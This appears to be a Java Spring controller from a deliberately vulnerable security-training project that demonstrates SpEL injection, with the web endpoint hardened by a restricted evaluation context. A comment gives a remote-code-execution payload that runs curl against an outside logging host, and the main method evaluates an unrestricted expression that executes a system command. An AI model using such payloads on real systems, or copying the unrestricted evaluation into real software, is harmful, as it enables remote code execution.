package org.joychou.controller;

import org.joychou.util.WebUtils;
import org.springframework.expression.ConstructorResolver;
import org.springframework.expression.ExpressionParser;
import org.springframework.expression.MethodResolver;
import org.springframework.expression.PropertyAccessor;
import org.springframework.expression.TypeLocator;
import org.springframework.expression.spel.support.StandardEvaluationContext;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;

import java.util.ArrayList;
import java.util.List;


/**
 * SpEL Injection
 *
 * @author JoyChou @2019-01-17
 */
@RestController
public class SpEL {

    /**
     * SpEL to RCE
     * http://localhost:8080/spel/vul/?expression=xxx.
     * xxx is urlencode(exp)
     * exp: T(java.lang.Runtime).getRuntime().exec("curl xxx.ceye.io")
     */
    @GetMapping("/spel/vuln")
    public String rce(String expression) {
        if (expression == null || expression.length() > 200) {
            throw new IllegalArgumentException("expression is not allowed");
        }
        ExpressionParser parser = new SpelExpressionParser();
        return WebUtils.escapeHtml(String.valueOf(parser.parseExpression(expression).getValue(newRestrictedContext())));
    }

    /**
     * Data-only evaluation context (equivalent of SimpleEvaluationContext, which needs Spring 4.3.15+):
     * no type references (T(...)), no constructors, no method calls and no property access,
     * so only literals and operators can be evaluated.
     */
    private static StandardEvaluationContext newRestrictedContext() {
        StandardEvaluationContext context = new StandardEvaluationContext();
        context.setTypeLocator(new TypeLocator() {
            @Override
            public Class<?> findType(String typeName) {
                throw new IllegalArgumentException("Type references are not allowed");
            }
        });
        context.setConstructorResolvers(new ArrayList<ConstructorResolver>());
        context.setMethodResolvers(new ArrayList<MethodResolver>());
        context.setPropertyAccessors(new ArrayList<PropertyAccessor>());
        return context;
    }

    public static void main(String[] args) {
        ExpressionParser parser = new SpelExpressionParser();
        String expression = "T(java.lang.Runtime).getRuntime().exec(\"open -a Calculator\")";
        String result = parser.parseExpression(expression).getValue().toString();
        System.out.println(result);
    }
}

